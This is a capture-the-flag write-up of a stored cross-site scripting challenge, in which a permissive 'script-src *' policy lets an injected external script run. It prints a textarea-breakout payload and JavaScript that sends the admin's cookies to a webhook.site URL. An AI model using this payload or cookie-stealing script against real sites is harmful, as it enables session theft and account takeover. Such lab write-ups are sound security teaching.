# **Challenge – Read my lips: No more scripts!**

## **Vulnerability**

**Stored Cross-Site Scripting (XSS) with Content Security Policy (CSP) bypass via external script loading.**
Although the application enforces a CSP policy that blocks **inline scripts**, it still allows execution of **externally hosted scripts** due to the permissive directive `script-src *`. This allows an attacker to inject a `<script src=…>` tag that loads malicious JavaScript from an external server controlled by the attacker.

## **Where**

The vulnerability is present in the **suggestions / post creation form**, specifically in the **content field**, of the application hosted at:

```
http://ssof2526.challenges.cwte.me:25254
```

The malicious payload is executed when the admin reviews a post submitted using **“Update post and send it for admin review”**.

## **Impact**

An attacker can:

* Bypass the deployed **Content Security Policy**.
* Execute arbitrary JavaScript in the **admin’s browser**.
* Steal the **admin’s cookies**, including the privileged `SECRET` cookie.

This proves that a **misconfigured CSP** can provide a **false sense of security** and still allow XSS exploitation.

## **Notes**

* Inline `<script>` blocks are blocked by CSP.
* External scripts are still allowed because of the weak directive:

  ```
  script-src *
  ```
* The injected payload loads a malicious script from **Webhook**, which serves attacker-controlled JavaScript.
* The external server must return:

  ```
  Content-Type: text/javascript
  ```
* This technique demonstrates how **script inclusion** can bypass inline script restrictions.

## **Steps to Reproduce**

1. Open the application at:

   ```
   http://ssof2526.challenges.cwte.me:25254
   ```

2. Go to the **suggestions / create post** form.

3. In the **content field**, inject the following payload to break out of the `<textarea>` and include an external script:

   ```html
   </textarea><script src="https://webhook.site/4751c11a-0772-4c92-804f-66c4048d4c44"></script>
   ```

4. Click **“Create Post”**.

5. On the preview page, click **“Update post and send it for admin review”**.

6. Configure the **Webhook response** as follows:

   * Set the response type to:

     ```
     Content-Type: text/javascript
     ```
   * Set the response body to:

     ```js
     window.location="https://webhook.site/4751c11a-0772-4c92-804f-66c4048d4c44?cookie="+document.cookie;
     ```

7. When the **admin opens the post**, the browser loads the external script from the webhook URL.

8. The malicious JavaScript executes in the admin’s browser and redirects the admin to the webhook with his cookies appended as a URL parameter.

9. Inspect the webhook logs and extract the **admin’s `SECRET` cookie**.

10. Submit the extracted value as the challenge flag.